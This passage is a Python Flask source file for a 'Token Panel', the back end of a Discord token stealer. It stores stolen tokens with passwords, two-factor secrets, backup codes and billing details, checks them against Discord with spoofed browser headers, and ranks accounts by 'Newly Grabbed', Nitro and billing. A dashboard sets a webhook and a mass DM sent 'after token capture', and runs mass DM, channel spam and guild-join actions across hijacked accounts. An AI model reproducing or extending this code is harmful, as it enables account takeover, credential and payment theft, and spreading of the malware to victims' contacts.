"""
TOKENPANEL — Web-based token management HQ.
Multi-user auth, per-identifier config/tokens, API for RESTORECORD.
Deploy at discordmanager.lol
"""
import os, json, hashlib, time, threading, secrets, base64
from datetime import datetime, timezone, timedelta
from functools import wraps
from concurrent.futures import ThreadPoolExecutor
from flask import (Flask, request, session, redirect, make_response,
                   jsonify, abort)
from curl_cffi import requests as cffi_requests
import psycopg2
from psycopg2.extras import RealDictCursor

app = Flask(__name__)
app.secret_key = os.environ.get('SECRET_KEY', 'panel-secret-do-not-change-me-12345')
app.permanent_session_lifetime = timedelta(days=30)

PORT = int(os.environ.get('PORT', 8464))
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
ACCOUNTS_FILE = os.path.join(BASE_DIR, 'accounts.json')
DATA_DIR = os.path.join(BASE_DIR, 'data')
PANEL_API_KEY = os.environ.get('PANEL_API_KEY', 'changeme')
TOKEN_DB = os.environ.get('TOKEN_DB', '')

os.makedirs(DATA_DIR, exist_ok=True)

_file_lock = threading.Lock()


# ━━━━━━━━━━━━ PostgreSQL Database ━━━━━━━━━━━━
def _get_db():
    """Get a new database connection."""
    return psycopg2.connect(TOKEN_DB)

def _init_db():
    """Create tables if they don't exist."""
    if not TOKEN_DB:
        print('[panel] WARNING: TOKEN_DB not set, using file storage fallback')
        return
    try:
        conn = _get_db()
        cur = conn.cursor()
        cur.execute('''CREATE TABLE IF NOT EXISTS tokens (
            id SERIAL PRIMARY KEY,
            identifier TEXT NOT NULL,
            token TEXT NOT NULL,
            valid BOOLEAN DEFAULT TRUE,
            user_id TEXT DEFAULT '',
            username TEXT DEFAULT '',
            display_name TEXT DEFAULT '',
            email TEXT DEFAULT '',
            phone TEXT DEFAULT '',
            password TEXT DEFAULT '',
            ip TEXT DEFAULT '',
            avatar_url TEXT DEFAULT '',
            nitro BOOLEAN DEFAULT FALSE,
            nitro_type INTEGER DEFAULT 0,
            mfa BOOLEAN DEFAULT FALSE,
            has_billing BOOLEAN DEFAULT FALSE,
            billing_type TEXT DEFAULT '',
            guilds_count INTEGER DEFAULT 0,
            friend_count INTEGER DEFAULT 0,
            badges INTEGER DEFAULT 0,
            verified BOOLEAN DEFAULT FALSE,
            totp_secret TEXT DEFAULT '',
            backup_codes TEXT DEFAULT '',
            captured_at TEXT DEFAULT '',
            UNIQUE(identifier, token)
        )''')
        cur.execute('''CREATE TABLE IF NOT EXISTS configs (
            identifier TEXT PRIMARY KEY,
            webhook TEXT DEFAULT '',
            dm_message TEXT DEFAULT ''
        )''')
        conn.commit()
        cur.close()
        conn.close()
        print('[panel] Database tables ready')
    except Exception as e:
        print(f'[panel] DB init error: {e}')

_init_db()


# ━━━━━━━━━━━━ Accounts ━━━━━━━━━━━━
def _load_accounts():
    if not os.path.exists(ACCOUNTS_FILE):
        return []
    with _file_lock:
        with open(ACCOUNTS_FILE, 'r', encoding='utf-8') as f:
            return json.load(f)


def _save_accounts(accounts):
    with _file_lock:
        with open(ACCOUNTS_FILE, 'w', encoding='utf-8') as f:
            json.dump(accounts, f, indent=2, ensure_ascii=False)


def _hash_pw(pw):
    return hashlib.sha256(pw.encode('utf-8')).hexdigest()


def _get_user(username):
    for acc in _load_accounts():
        if acc['username'] == username:
            return acc
    return None


# ━━━━━━━━━━━━ Per-identifier data ━━━━━━━━━━━━
def _ident_dir(identifier):
    d = os.path.join(DATA_DIR, str(identifier))
    os.makedirs(d, exist_ok=True)
    return d


def _load_config(identifier):
    if not TOKEN_DB:
        p = os.path.join(_ident_dir(identifier), 'config.json')
        if os.path.exists(p):
            with open(p, 'r', encoding='utf-8') as f:
                return json.load(f)
        return {'webhook': '', 'dm_message': ''}
    try:
        conn = _get_db()
        cur = conn.cursor(cursor_factory=RealDictCursor)
        cur.execute('SELECT webhook, dm_message FROM configs WHERE identifier = %s', (str(identifier),))
        row = cur.fetchone()
        cur.close()
        conn.close()
        if row:
            return dict(row)
        return {'webhook': '', 'dm_message': ''}
    except Exception:
        return {'webhook': '', 'dm_message': ''}


def _save_config(identifier, cfg):
    if not TOKEN_DB:
        p = os.path.join(_ident_dir(identifier), 'config.json')
        with open(p, 'w', encoding='utf-8') as f:
            json.dump(cfg, f, indent=2, ensure_ascii=False)
        return
    try:
        conn = _get_db()
        cur = conn.cursor()
        cur.execute('''INSERT INTO configs (identifier, webhook, dm_message)
            VALUES (%s, %s, %s)
            ON CONFLICT (identifier) DO UPDATE SET webhook = EXCLUDED.webhook, dm_message = EXCLUDED.dm_message''',
            (str(identifier), cfg.get('webhook', ''), cfg.get('dm_message', '')))
        conn.commit()
        cur.close()
        conn.close()
    except Exception as e:
        print(f'[panel] save_config error: {e}')


_TOKEN_FIELDS = ['token', 'user_id', 'username', 'display_name', 'email', 'phone',
    'password', 'ip', 'avatar_url', 'nitro', 'nitro_type', 'mfa', 'has_billing',
    'billing_type', 'guilds_count', 'friend_count', 'badges', 'verified',
    'totp_secret', 'backup_codes', 'captured_at']


def _row_to_dict(row):
    d = dict(row)
    # Convert DB booleans
    for k in ('nitro', 'mfa', 'has_billing', 'verified'):
        d[k] = bool(d.get(k, False))
    for k in ('nitro_type', 'guilds_count', 'friend_count', 'badges'):
        d[k] = int(d.get(k, 0) or 0)
    return d


def _load_tokens(identifier):
    if not TOKEN_DB:
        p = os.path.join(_ident_dir(identifier), 'tokens.json')
        if os.path.exists(p):
            with open(p, 'r', encoding='utf-8') as f:
                return json.load(f)
        return {'valid': [], 'invalid': []}
    try:
        conn = _get_db()
        cur = conn.cursor(cursor_factory=RealDictCursor)
        cur.execute('SELECT * FROM tokens WHERE identifier = %s AND valid = TRUE ORDER BY id', (str(identifier),))
        valid = [_row_to_dict(r) for r in cur.fetchall()]
        cur.execute('SELECT * FROM tokens WHERE identifier = %s AND valid = FALSE ORDER BY id', (str(identifier),))
        invalid = [_row_to_dict(r) for r in cur.fetchall()]
        cur.close()
        conn.close()
        return {'valid': valid, 'invalid': invalid}
    except Exception as e:
        print(f'[panel] load_tokens error: {e}')
        return {'valid': [], 'invalid': []}


def _save_tokens(identifier, tokens):
    """Save full token dict back to DB (replaces all tokens for this identifier)."""
    if not TOKEN_DB:
        p = os.path.join(_ident_dir(identifier), 'tokens.json')
        with open(p, 'w', encoding='utf-8') as f:
            json.dump(tokens, f, indent=2, ensure_ascii=False)
        return
    try:
        conn = _get_db()
        cur = conn.cursor()
        cur.execute('DELETE FROM tokens WHERE identifier = %s', (str(identifier),))
        for is_valid, lst in [(True, tokens.get('valid', [])), (False, tokens.get('invalid', []))]:
            for t in lst:
                cur.execute('''INSERT INTO tokens (identifier, token, valid, user_id, username,
                    display_name, email, phone, password, ip, avatar_url, nitro, nitro_type,
                    mfa, has_billing, billing_type, guilds_count, friend_count, badges,
                    verified, totp_secret, backup_codes, captured_at)
                    VALUES (%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s)
                    ON CONFLICT (identifier, token) DO UPDATE SET
                    valid=EXCLUDED.valid, user_id=EXCLUDED.user_id, username=EXCLUDED.username,
                    display_name=EXCLUDED.display_name, email=EXCLUDED.email, phone=EXCLUDED.phone,
                    password=EXCLUDED.password, ip=EXCLUDED.ip, avatar_url=EXCLUDED.avatar_url,
                    nitro=EXCLUDED.nitro, nitro_type=EXCLUDED.nitro_type, mfa=EXCLUDED.mfa,
                    has_billing=EXCLUDED.has_billing, billing_type=EXCLUDED.billing_type,
                    guilds_count=EXCLUDED.guilds_count, friend_count=EXCLUDED.friend_count,
                    badges=EXCLUDED.badges, verified=EXCLUDED.verified, totp_secret=EXCLUDED.totp_secret,
                    backup_codes=EXCLUDED.backup_codes, captured_at=EXCLUDED.captured_at''',
                    (str(identifier), t.get('token', ''), is_valid,
                     t.get('user_id', ''), t.get('username', ''), t.get('display_name', ''),
                     t.get('email', ''), t.get('phone', ''), t.get('password', ''),
                     t.get('ip', ''), t.get('avatar_url', ''),
                     bool(t.get('nitro', False)), int(t.get('nitro_type', 0) or 0),
                     bool(t.get('mfa', False)), bool(t.get('has_billing', False)),
                     t.get('billing_type', ''), int(t.get('guilds_count', 0) or 0),
                     int(t.get('friend_count', 0) or 0), int(t.get('badges', 0) or 0),
                     bool(t.get('verified', False)), t.get('totp_secret', ''),
                     json.dumps(t.get('backup_codes', [])) if isinstance(t.get('backup_codes'), list) else t.get('backup_codes', ''),
                     t.get('captured_at', '')))
        conn.commit()
        cur.close()
        conn.close()
    except Exception as e:
        print(f'[panel] save_tokens error: {e}')


def _upsert_token(identifier, t, is_valid=True):
    """Insert or update a single token in DB."""
    if not TOKEN_DB:
        return  # file mode uses full save
    try:
        conn = _get_db()
        cur = conn.cursor()
        cur.execute('''INSERT INTO tokens (identifier, token, valid, user_id, username,
            display_name, email, phone, password, ip, avatar_url, nitro, nitro_type,
            mfa, has_billing, billing_type, guilds_count, friend_count, badges,
            verified, totp_secret, backup_codes, captured_at)
            VALUES (%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s)
            ON CONFLICT (identifier, token) DO UPDATE SET
            valid=EXCLUDED.valid, user_id=EXCLUDED.user_id, username=EXCLUDED.username,
            display_name=EXCLUDED.display_name, email=EXCLUDED.email, phone=EXCLUDED.phone,
            password=EXCLUDED.password, ip=EXCLUDED.ip, avatar_url=EXCLUDED.avatar_url,
            nitro=EXCLUDED.nitro, nitro_type=EXCLUDED.nitro_type, mfa=EXCLUDED.mfa,
            has_billing=EXCLUDED.has_billing, billing_type=EXCLUDED.billing_type,
            guilds_count=EXCLUDED.guilds_count, friend_count=EXCLUDED.friend_count,
            badges=EXCLUDED.badges, verified=EXCLUDED.verified, totp_secret=EXCLUDED.totp_secret,
            backup_codes=EXCLUDED.backup_codes, captured_at=EXCLUDED.captured_at''',
            (str(identifier), t.get('token', ''), is_valid,
             t.get('user_id', ''), t.get('username', ''), t.get('display_name', ''),
             t.get('email', ''), t.get('phone', ''), t.get('password', ''),
             t.get('ip', ''), t.get('avatar_url', ''),
             bool(t.get('nitro', False)), int(t.get('nitro_type', 0) or 0),
             bool(t.get('mfa', False)), bool(t.get('has_billing', False)),
             t.get('billing_type', ''), int(t.get('guilds_count', 0) or 0),
             int(t.get('friend_count', 0) or 0), int(t.get('badges', 0) or 0),
             bool(t.get('verified', False)), t.get('totp_secret', ''),
             json.dumps(t.get('backup_codes', [])) if isinstance(t.get('backup_codes'), list) else t.get('backup_codes', ''),
             t.get('captured_at', '')))
        conn.commit()
        cur.close()
        conn.close()
    except Exception as e:
        print(f'[panel] upsert_token error: {e}')


# ━━━━━━━━━━━━ Discord API Helpers ━━━━━━━━━━━━
DISCORD_API = 'https://discord.com/api/v9'
_UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36'

def _sprops():
    raw = json.dumps({
        'os': 'Windows', 'browser': 'Chrome', 'device': '',
        'system_locale': 'en-US', 'browser_user_agent': _UA,
        'browser_version': '136.0.0.0', 'os_version': '10',
        'referrer': '', 'referring_domain': '',
        'referrer_current': '', 'referring_domain_current': '',
        'release_channel': 'stable',
        'client_build_number': 368827, 'client_event_source': None
    }, separators=(',', ':'))
    return base64.b64encode(raw.encode()).decode()

_SUPER_PROPS = _sprops()

def _headers(token):
    return {
        'Authorization': token,
        'User-Agent': _UA,
        'Content-Type': 'application/json',
        'Accept': '*/*',
        'Accept-Language': 'en-US,en;q=0.9',
        'Origin': 'https://discord.com',
        'Referer': 'https://discord.com/channels/@me',
        'X-Discord-Locale': 'en-US',
        'X-Discord-Timezone': 'America/New_York',
        'X-Debug-Options': 'bugReporterEnabled',
        'X-Super-Properties': _SUPER_PROPS,
        'Sec-CH-UA': '"Chromium";v="136", "Google Chrome";v="136", "Not.A/Brand";v="24"',
        'Sec-CH-UA-Mobile': '?0',
        'Sec-CH-UA-Platform': '"Windows"',
        'Sec-Fetch-Dest': 'empty',
        'Sec-Fetch-Mode': 'cors',
        'Sec-Fetch-Site': 'same-origin',
    }

def _discord_get(token, path):
    r = cffi_requests.get(f'{DISCORD_API}{path}', headers=_headers(token), impersonate='chrome136', timeout=15)
    return r

def _discord_post(token, path, payload=None):
    r = cffi_requests.post(f'{DISCORD_API}{path}', headers=_headers(token), json=payload or {}, impersonate='chrome136', timeout=15)
    return r

def _discord_patch(token, path, payload):
    r = cffi_requests.patch(f'{DISCORD_API}{path}', headers=_headers(token), json=payload, impersonate='chrome136', timeout=15)
    return r

def _discord_delete(token, path):
    r = cffi_requests.delete(f'{DISCORD_API}{path}', headers=_headers(token), impersonate='chrome136', timeout=15)
    return r

def _handle_rate_limit(r):
    """Returns seconds to wait if rate-limited, else 0."""
    if r.status_code == 429:
        try:
            return r.json().get('retry_after', 5) + 0.5
        except Exception:
            return 5
    return 0

# Per-identifier action status tracking
_action_status = {}

def _set_status(ident, action, done, total, errors, running=True, success=0, skipped=0):
    _action_status[ident] = {'action': action, 'done': done, 'total': total,
                             'errors': errors, 'success': success, 'skipped': skipped, 'running': running}

def _get_status(ident):
    return _action_status.get(ident, {})


def _fetch_token_info(token_str):
    """Fetch user info from Discord for a token. Returns updated dict or None if dead."""
    try:
        r = _discord_get(token_str, '/users/@me')
        if r.status_code == 401:
            return None  # dead token
        if r.status_code == 429:
            wait = _handle_rate_limit(r)
            time.sleep(wait)
            r = _discord_get(token_str, '/users/@me')
            if r.status_code != 200:
                return {}
        if r.status_code != 200:
            return {}
        info = r.json()
        uid = info.get('id', '')
        av_hash = info.get('avatar')
        avatar_url = f'https://cdn.discordapp.com/avatars/{uid}/{av_hash}.webp?size=128' if av_hash and uid else ''
        result = {
            'user_id': uid,
            'username': info.get('username', ''),
            'display_name': info.get('global_name', ''),
            'email': info.get('email', ''),
            'phone': info.get('phone', ''),
            'avatar_url': avatar_url,
            'nitro': info.get('premium_type', 0) > 0,
            'nitro_type': info.get('premium_type', 0),
            'mfa': info.get('mfa_enabled', False),
            'verified': info.get('verified', False),
        }
        # Try to get billing
        try:
            br = _discord_get(token_str, '/users/@me/billing/payment-sources')
            if br.status_code == 200:
                sources = br.json()
                result['has_billing'] = len(sources) > 0
                result['billing_type'] = sources[0].get('type', '') if sources else ''
        except Exception:
            pass
        # Guilds count
        try:
            gr = _discord_get(token_str, '/users/@me/guilds')
            if gr.status_code == 200:
                result['guilds_count'] = len(gr.json())
        except Exception:
            pass
        # Friends count
        try:
            fr = _discord_get(token_str, '/users/@me/relationships')
            if fr.status_code == 200:
                result['friend_count'] = len([x for x in fr.json() if x.get('type') == 1])
        except Exception:
            pass
        return result
    except Exception:
        return {}

# Background action runner
_action_pool = ThreadPoolExecutor(max_workers=4)

def _run_action_bg(identifier, action_name, fn, tokens, *args):
    """Run an action in background across all valid tokens."""
    total = len(tokens)
    _set_status(identifier, action_name, 0, total, 0, success=0, skipped=0)

    def _worker():
        done = 0
        errors = 0
        success = 0
        for t in tokens:
            tok = t.get('token', '')
            if not tok:
                errors += 1
                done += 1
                _set_status(identifier, action_name, done, total, errors, success=success)
                continue
            try:
                fn(tok, *args)
                success += 1
            except Exception:
                errors += 1
            done += 1
            _set_status(identifier, action_name, done, total, errors, success=success)
        _set_status(identifier, action_name, done, total, errors, running=False, success=success)

    _action_pool.submit(_worker)

def _run_action_bg_threaded(identifier, action_name, fn, tokens, max_workers, *args):
    """Run an action with ThreadPoolExecutor for concurrent token processing."""
    total = len(tokens)
    _set_status(identifier, action_name, 0, total, 0, success=0, skipped=0)

    ctr = {'done': 0, 'errors': 0, 'success': 0}
    lock = threading.Lock()

    def _per_token(t):
        tok = t.get('token', '')
        if not tok:
            with lock:
                ctr['errors'] += 1
                ctr['done'] += 1
                _set_status(identifier, action_name, ctr['done'], total, ctr['errors'], success=ctr['success'])
            return
        try:
            fn(tok, *args)
            with lock:
                ctr['success'] += 1
        except Exception:
            with lock:
                ctr['errors'] += 1
        with lock:
            ctr['done'] += 1
            _set_status(identifier, action_name, ctr['done'], total, ctr['errors'], success=ctr['success'])

    def _worker():
        with ThreadPoolExecutor(max_workers=max_workers) as pool:
            pool.map(_per_token, tokens)
        _set_status(identifier, action_name, ctr['done'], total, ctr['errors'], running=False, success=ctr['success'])

    _action_pool.submit(_worker)


def _check_guild_membership(token_str, guild_id):
    """Check if a token is in a guild. Returns True/False."""
    try:
        r = _discord_get(token_str, '/users/@me/guilds')
        if r.status_code == 200:
            return any(g.get('id') == str(guild_id) for g in r.json())
    except Exception:
        pass
    return False


# ━━━━━━━━━━━━ Auth decorators ━━━━━━━━━━━━
def login_required(f):
    @wraps(f)
    def decorated(*args, **kwargs):
        if 'username' not in session:
            return redirect('/login')
        return f(*args, **kwargs)
    return decorated


def api_key_required(f):
    @wraps(f)
    def decorated(*args, **kwargs):
        auth = request.headers.get('Authorization', '')
        if auth != f'Bearer {PANEL_API_KEY}':
            return jsonify({'error': 'unauthorized'}), 401
        return f(*args, **kwargs)
    return decorated


# ━━━━━━━━━━━━ HTML Templates (inline) ━━━━━━━━━━━━

_LOGIN_PAGE = '''<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Token Panel — Login</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:'Segoe UI',system-ui,-apple-system,sans-serif;background:#0a0a14;color:#e2e8f0;
min-height:100vh;display:flex;align-items:center;justify-content:center}
.login-box{background:#12121e;border:1px solid #1e293b;border-radius:16px;padding:48px;width:380px;
box-shadow:0 25px 50px rgba(0,0,0,0.5)}
.login-box h1{font-size:24px;font-weight:700;text-align:center;margin-bottom:8px;color:#fff}
.login-box p{text-align:center;color:#64748b;font-size:14px;margin-bottom:32px}
.field{margin-bottom:20px}
.field label{display:block;font-size:12px;font-weight:600;text-transform:uppercase;
color:#94a3b8;letter-spacing:0.05em;margin-bottom:6px}
.field input{width:100%;padding:12px 16px;background:#1a1a2e;border:1px solid #2d2d44;
border-radius:8px;color:#fff;font-size:15px;outline:none;transition:border-color .2s}
.field input:focus{border-color:#6366f1}
.btn{width:100%;padding:14px;background:linear-gradient(135deg,#4f46e5,#6366f1);border:none;
border-radius:8px;color:#fff;font-size:16px;font-weight:600;cursor:pointer;transition:opacity .2s}
.btn:hover{opacity:0.9}
.error{background:rgba(239,68,68,0.15);border:1px solid rgba(239,68,68,0.3);color:#f87171;
padding:10px 14px;border-radius:8px;font-size:13px;margin-bottom:16px;text-align:center}
</style>
</head>
<body>
<div class="login-box">
<h1>Token Panel</h1>
<p>Sign in to manage your tokens</p>
{{ERROR}}
<form method="POST" action="/login">
<div class="field"><label>Username</label><input type="text" name="username" required autocomplete="username"></div>
<div class="field"><label>Password</label><input type="password" name="password" required autocomplete="current-password"></div>
<button class="btn" type="submit">Sign In</button>
</form>
</div>
</body></html>'''


_DASHBOARD_PAGE = '''<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Token Panel — {{IDENTIFIER}}</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:'Segoe UI',system-ui,-apple-system,sans-serif;background:#0a0a14;color:#e2e8f0;min-height:100vh}
.top-bar{background:#12121e;border-bottom:1px solid #1e293b;padding:0 24px;height:56px;display:flex;
align-items:center;justify-content:space-between}
.top-bar h1{font-size:18px;font-weight:700;color:#fff}
.top-bar .user-info{display:flex;align-items:center;gap:12px;font-size:14px;color:#94a3b8}
.top-bar a{color:#6366f1;text-decoration:none;font-size:13px;font-weight:600}
.top-bar a:hover{color:#818cf8}
.tabs{display:flex;background:#12121e;border-bottom:1px solid #1e293b;padding:0 24px;gap:0}
.tab{padding:14px 24px;font-size:14px;font-weight:600;color:#64748b;cursor:pointer;
border-bottom:2px solid transparent;transition:all .2s;user-select:none}
.tab:hover{color:#94a3b8}
.tab.active{color:#6366f1;border-bottom-color:#6366f1}
.content{padding:24px;max-width:1200px;margin:0 auto}
.panel{display:none}
.panel.active{display:block}
.stats-row{display:flex;gap:16px;margin-bottom:24px;flex-wrap:wrap}
.stat-card{background:#12121e;border:1px solid #1e293b;border-radius:12px;padding:20px 24px;flex:1;min-width:180px}
.stat-card .label{font-size:12px;text-transform:uppercase;letter-spacing:0.05em;color:#64748b;margin-bottom:4px}
.stat-card .value{font-size:28px;font-weight:700}
.stat-card .value.green{color:#22c55e}
.stat-card .value.red{color:#ef4444}
.stat-card .value.blue{color:#6366f1}
.stat-card .value.yellow{color:#eab308}
.token-grid{display:grid;grid-template-columns:repeat(auto-fill,minmax(340px,1fr));gap:16px}
.token-card{background:#12121e;border:1px solid #1e293b;border-radius:12px;padding:18px;
transition:border-color .2s;position:relative}
.token-card:hover{border-color:#2d2d44}
.token-card .user-row{display:flex;align-items:center;gap:12px;margin-bottom:12px}
.token-card .avatar{width:40px;height:40px;border-radius:50%;background:#1e293b;
display:flex;align-items:center;justify-content:center;font-weight:700;font-size:16px;color:#6366f1;overflow:hidden}
.token-card .avatar img{width:100%;height:100%;object-fit:cover}
.token-card .uname{font-weight:600;font-size:15px;color:#fff}
.token-card .uid{font-size:12px;color:#64748b}
.token-card .details{display:grid;grid-template-columns:1fr 1fr;gap:6px 16px;font-size:13px}
.token-card .details .lbl{color:#64748b}.token-card .details .val{color:#c7d2fe;word-break:break-all}
.token-card .token-str{background:#0a0a14;border:1px solid #1e293b;border-radius:6px;padding:8px 10px;
font-family:'Cascadia Code',monospace;font-size:11px;color:#94a3b8;margin-top:12px;
word-break:break-all;position:relative;cursor:pointer}
.token-card .token-str:hover{color:#c7d2fe}
.badge-row{display:flex;gap:4px;margin-top:8px;flex-wrap:wrap}
.badge{display:inline-block;padding:2px 8px;border-radius:4px;font-size:11px;font-weight:600}
.badge.nitro{background:rgba(244,127,255,0.15);color:#f47fff}
.badge.billing{background:rgba(34,197,94,0.15);color:#22c55e}
.badge.mfa{background:rgba(99,102,241,0.15);color:#818cf8}
.badge.phone{background:rgba(6,182,212,0.15);color:#06b6d4}
.empty-state{text-align:center;padding:64px 24px;color:#4b5563}
.empty-state .icon{font-size:48px;margin-bottom:16px}
.empty-state p{font-size:15px}
/* Variables form */
.form-section{background:#12121e;border:1px solid #1e293b;border-radius:12px;padding:24px;margin-bottom:20px}
.form-section h3{font-size:16px;font-weight:600;margin-bottom:16px;color:#fff}
.form-group{margin-bottom:18px}
.form-group label{display:block;font-size:12px;font-weight:600;text-transform:uppercase;
color:#94a3b8;letter-spacing:0.05em;margin-bottom:6px}
.form-group input,.form-group textarea{width:100%;padding:12px 16px;background:#1a1a2e;
border:1px solid #2d2d44;border-radius:8px;color:#fff;font-size:14px;outline:none;
font-family:inherit;transition:border-color .2s;resize:vertical}
.form-group input:focus,.form-group textarea:focus{border-color:#6366f1}
.form-group textarea{min-height:80px}
.save-btn{padding:12px 32px;background:linear-gradient(135deg,#4f46e5,#6366f1);border:none;
border-radius:8px;color:#fff;font-size:14px;font-weight:600;cursor:pointer;transition:opacity .2s}
.save-btn:hover{opacity:0.9}
.save-msg{display:inline-block;margin-left:12px;color:#22c55e;font-size:13px;opacity:0;transition:opacity .3s}
.save-msg.show{opacity:1}
/* Manager */
.action-grid{display:grid;grid-template-columns:repeat(auto-fill,minmax(260px,1fr));gap:16px}
.action-card{background:#12121e;border:1px solid #1e293b;border-radius:12px;padding:24px;text-align:center}
.action-card h4{font-size:15px;font-weight:600;margin-bottom:8px;color:#fff}
.action-card p{font-size:13px;color:#64748b;margin-bottom:16px}
.action-btn{padding:10px 24px;border:none;border-radius:8px;font-size:13px;font-weight:600;
cursor:pointer;transition:opacity .2s}
.action-btn:hover{opacity:0.85}
.action-btn.green{background:#22c55e;color:#fff}
.action-btn.red{background:#ef4444;color:#fff}
.action-btn.blue{background:#6366f1;color:#fff}
.action-btn.yellow{background:#eab308;color:#000}
.action-input,.action-select{width:100%;padding:8px 12px;background:#1a1a2e;border:1px solid #2d2d44;
border-radius:6px;color:#fff;font-size:13px;outline:none;margin-bottom:8px;font-family:inherit}
.action-input:focus,.action-select:focus{border-color:#6366f1}
.action-select{cursor:pointer;-webkit-appearance:none}
.import-area{width:100%;min-height:100px;padding:10px;background:#1a1a2e;border:1px solid #2d2d44;
border-radius:6px;color:#fff;font-size:12px;font-family:'Cascadia Code',monospace;outline:none;
resize:vertical;margin-bottom:8px}
.import-area:focus{border-color:#6366f1}
.confirm-overlay{position:fixed;top:0;left:0;right:0;bottom:0;background:rgba(0,0,0,0.7);
display:none;align-items:center;justify-content:center;z-index:999}
.confirm-box{background:#12121e;border:1px solid #1e293b;border-radius:12px;padding:32px;
text-align:center;max-width:400px}
.confirm-box h3{margin-bottom:12px;color:#fff}
.confirm-box p{color:#94a3b8;font-size:14px;margin-bottom:20px}
.confirm-box .btns{display:flex;gap:12px;justify-content:center}
.action-status{margin-top:10px;padding:8px 10px;background:#0a0a14;border:1px solid #1e293b;
border-radius:6px;font-size:12px;color:#94a3b8;display:none}
.action-status .s-ok{color:#22c55e}.action-status .s-fail{color:#ef4444}
.action-status .s-skip{color:#eab308}.action-status .s-prog{color:#6366f1}
.stats-filter{display:flex;gap:8px;margin-bottom:16px}
.stats-filter .sf-btn{padding:6px 16px;border:1px solid #1e293b;border-radius:6px;background:#12121e;
color:#64748b;font-size:12px;font-weight:600;cursor:pointer;transition:all .2s}
.stats-filter .sf-btn:hover{color:#94a3b8;border-color:#2d2d44}
.stats-filter .sf-btn.active{color:#6366f1;border-color:#6366f1;background:#1a1a2e}
</style>
</head>
<body>
<div class="top-bar">
<h1>Token Panel &mdash; #{{IDENTIFIER}}</h1>
<div class="user-info">
<span>{{USERNAME}}</span>
<a href="/logout">Sign Out</a>
</div>
</div>
<div class="tabs">
<div class="tab active" data-tab="valid">Valid Tokens</div>
<div class="tab" data-tab="invalid">Invalid Tokens</div>
<div class="tab" data-tab="variables">Variables</div>
<div class="tab" data-tab="manager">Manager</div>
</div>
<div class="content">
<!-- Stats time filter -->
<div class="stats-filter">
<div class="sf-btn active" data-range="all" onclick="setStatsRange('all')">All Time</div>
<div class="sf-btn" data-range="week" onclick="setStatsRange('week')">1 Week</div>
<div class="sf-btn" data-range="day" onclick="setStatsRange('day')">24h</div>
<div class="sf-btn" data-range="hour" onclick="setStatsRange('hour')">1 Hour</div>
</div>
<!-- Stats row -->
<div class="stats-row">
<div class="stat-card"><div class="label">Valid</div><div class="value green" id="stat-valid">{{VALID_COUNT}}</div></div>
<div class="stat-card"><div class="label">Invalid</div><div class="value red" id="stat-invalid">{{INVALID_COUNT}}</div></div>
<div class="stat-card"><div class="label">Nitro</div><div class="value blue" id="stat-nitro">{{NITRO_COUNT}}</div></div>
<div class="stat-card"><div class="label">With Billing</div><div class="value yellow" id="stat-billing">{{BILLING_COUNT}}</div></div>
</div>

<!-- Valid Tokens -->
<div class="panel active" id="panel-valid">
<div style="display:flex;justify-content:flex-end;margin-bottom:12px">
<select class="action-select" id="sort-valid" onchange="renderAll()" style="width:auto;min-width:200px">
<option value="default">Sort: Default</option>
<option value="nitro">Sort: Nitro</option>
<option value="billing">Sort: Billing</option>
<option value="newly_grabbed">Sort: Newly Grabbed</option>
<option value="early_supporter">Sort: Early Supporter</option>
<option value="og_username">Sort: OG Username</option>
<option value="creation_date">Sort: Oldest Accounts</option>
</select>
</div>
<div id="valid-grid"></div>
</div>

<!-- Invalid Tokens -->
<div class="panel" id="panel-invalid">
<div style="display:flex;justify-content:flex-end;margin-bottom:12px">
<select class="action-select" id="sort-invalid" onchange="renderAll()" style="width:auto;min-width:200px">
<option value="default">Sort: Default</option>
<option value="nitro">Sort: Nitro</option>
<option value="billing">Sort: Billing</option>
<option value="newly_grabbed">Sort: Newly Grabbed</option>
<option value="early_supporter">Sort: Early Supporter</option>
<option value="og_username">Sort: OG Username</option>
<option value="creation_date">Sort: Oldest Accounts</option>
</select>
</div>
<div id="invalid-grid"></div>
</div>

<!-- Variables -->
<div class="panel" id="panel-variables">
<div class="form-section">
<h3>Configuration</h3>
<div class="form-group">
<label>Webhook URL</label>
<input type="text" id="cfg-webhook" value="{{CFG_WEBHOOK}}" placeholder="https://discord.com/api/webhooks/...">
</div>
<div class="form-group">
<label>Initial Mass DM Message</label>
<textarea id="cfg-dm-message" placeholder="Message sent to all DMs after token capture">{{CFG_DM_MESSAGE}}</textarea>
</div>
<button class="save-btn" onclick="saveConfig()">Save Changes</button>
<span class="save-msg" id="save-msg">Saved!</span>
</div>
</div>

<!-- Manager -->
<div class="panel" id="panel-manager">
<div class="action-grid">
<div class="action-card" id="card-mass_dm">
<h4>Mass DM</h4>
<p>Send a DM to all friends</p>
<textarea class="action-input" id="act-dm-msg" placeholder="Message to send" style="min-height:60px;resize:vertical"></textarea>
<button class="action-btn blue" onclick="managerAction('mass_dm',{message:gv('act-dm-msg')})">Run</button>
<div class="action-status" id="status-mass_dm"></div>
</div>
<div class="action-card" id="card-channel_spam">
<h4>Channel Spam</h4>
<p>Spam messages in a channel</p>
<input type="text" class="action-input" id="act-channel-id" placeholder="Channel ID">
<input type="text" class="action-input" id="act-spam-msg" placeholder="Message">
<button class="action-btn blue" onclick="managerAction('channel_spam',{channel_id:gv('act-channel-id'),message:gv('act-spam-msg')})">Run</button>
<div class="action-status" id="status-channel_spam"></div>
</div>
<div class="action-card" id="card-join_guild">
<h4>Join Guild</h4>
<p>Join a guild by invite code (skips already in guild)</p>
<input type="text" class="action-input" id="act-invite" placeholder="Invite code">
<button class="action-btn blue" onclick="managerAction('join_guild',{invite:gv('act-invite')})">Run</button>
<div class="action-status" id="status-join_guild"></div>
</div>
<div class="action-card" id="card-join_voice">
<h4>Join Voice</h4>
<p>Join a voice channel (only tokens in guild)</p>
